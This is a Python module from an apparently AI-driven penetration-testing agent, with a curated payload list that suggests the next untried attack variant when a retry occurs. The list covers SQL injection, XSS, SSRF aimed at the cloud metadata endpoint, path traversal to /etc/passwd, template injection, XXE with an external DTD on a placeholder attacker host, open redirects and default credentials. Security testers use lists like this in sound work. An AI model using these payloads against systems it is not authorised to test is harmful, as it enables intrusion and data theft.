"""
pentagent.knowledge.techniques - biblioteca deterministica e offline de
variantes concretas de tecnica/payload por classe de vulnerabilidade
(Fase 27).

Nao substitui o LLM (que ainda adapta sintaxe/encoding ao alvo real), mas
da um CARDAPIO concreto de variantes conhecidas para duas coisas:

  1. reduzir alucinacao de payload generico desconectado do contexto real
     do achado (a lista aqui e so um ponto de partida testado, nao uma
     garantia de sucesso contra nenhum alvo especifico);
  2. alimentar o retry estruturado (Fase 25, `Orchestrator._apply_retry_note`)
     com uma SUGESTAO CONCRETA de proxima variante ainda nao tentada, em vez
     de so instruir "tente algo diferente" sem dizer o que - reduz a chance
     do agente martelar formas levemente reescritas do MESMO payload.

Mapeamento 100% por casamento de texto (sem chamada a LLM nem rede externa),
na mesma linha de `pentagent.knowledge.mitre`.
"""
from __future__ import annotations

from typing import Dict, List, Optional

# Uma entrada por classe de vulnerabilidade; ordem reflete o que costuma
# testar primeiro/mais barato antes de variantes mais especificas de motor
# de banco/template engine.
TECHNIQUES: Dict[str, List[str]] = {
    "sqli": [
        "' OR '1'='1",
        "' OR '1'='1' -- -",
        "' UNION SELECT NULL-- -",
        "1' AND SLEEP(5)-- -",
        "1 AND 1=CONVERT(int,(SELECT @@version))--",
        "'; WAITFOR DELAY '0:0:5'--",
    ],
    "xss": [
        "<script>alert(1)</script>",
        "\"><svg onload=alert(1)>",
        "'><img src=x onerror=alert(1)>",
        "javascript:alert(1)",
        "<svg/onload=alert(String.fromCharCode(88,83,83))>",
    ],
    "ssrf": [
        "http://127.0.0.1/",
        "http://169.254.169.254/latest/meta-data/",
        "http://localhost:80/",
        "http://[::1]/",
        "http://0.0.0.0/",
        "file:///etc/passwd",
    ],
    "idor": [
        "incrementar/decrementar o ID do objeto em 1",
        "trocar o ID por um identificador de outro usuario conhecido",
        "remover o cabecalho/parametro de autorizacao e repetir a chamada",
        "trocar o metodo HTTP (GET<->POST<->PUT) mantendo o mesmo ID",
    ],
    "path_traversal": [
        "../../../../etc/passwd",
        "..%2f..%2f..%2fetc%2fpasswd",
        "....//....//....//etc/passwd",
        "/etc/passwd%00",
        "..\\..\\..\\windows\\win.ini",
    ],
    "ssti": [
        "{{7*7}}",
        "${7*7}",
        "#{7*7}",
        "{{config.items()}}",
        "{{self.__init__.__globals__}}",
    ],
    "xxe": [
        '<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>',
        '<!DOCTYPE foo [<!ENTITY % xxe SYSTEM "http://ATTACKER/evil.dtd">%xxe;]>',
    ],
    "open_redirect": [
        "//evil.example.com",
        "/\\evil.example.com",
        "https:evil.example.com",
    ],
    "default_credential": [
        "admin:admin", "admin:password", "root:root", "admin:123456",
    ],
}

# Sinonimos/variacoes de texto (pt-br e en) que apontam para a mesma chave
# acima - casamento por substring, deliberadamente simples.
_ALIASES: Dict[str, str] = {
    "sql injection": "sqli", "sql-injection": "sqli", "injecao sql": "sqli",
    "cross-site scripting": "xss", "injecao de script": "xss",
    "server-side request forgery": "ssrf",
    "insecure direct object reference": "idor",
    "directory traversal": "path_traversal", "traversal": "path_traversal",
    "lfi": "path_traversal",
    "server-side template injection": "ssti",
    "xml external entity": "xxe",
    "redirecionamento": "open_redirect",
    "credencial padrao": "default_credential", "default account": "default_credential",
}


def resolve_category(text: str) -> Optional[str]:
    """Casa um texto livre (categoria/titulo/objetivo/comando) com uma
    chave de `TECHNIQUES`. Mesma filosofia de normalizacao simples usada em
    `pentagent.knowledge.mitre.map_finding` - sem LLM, sem rede."""
    blob = (text or "").lower()
    for key in TECHNIQUES:
        if key in blob or key.replace("_", " ") in blob or key.replace("_", "-") in blob:
            return key
    for alias, key in _ALIASES.items():
        if alias in blob:
            return key
    return None


def variants_for(category: str) -> List[str]:
    """Lista de variantes conhecidas para a categoria (vazia se desconhecida)."""
    return list(TECHNIQUES.get(category, []))


def next_variant(category: str, tried_text: str) -> Optional[str]:
    """Primeira variante da categoria que NAO aparece (como substring,
    case-insensitive) no texto ja tentado (comandos/objetivos anteriores).
    Deterministico - a mesma dupla (categoria, historico) sempre devolve a
    mesma sugestao. None se a categoria e desconhecida ou todas as
    variantes conhecidas ja foram tentadas."""
    tried_blob = (tried_text or "").lower()
    for v in TECHNIQUES.get(category, []):
        if v.lower() not in tried_blob:
            return v
    return None
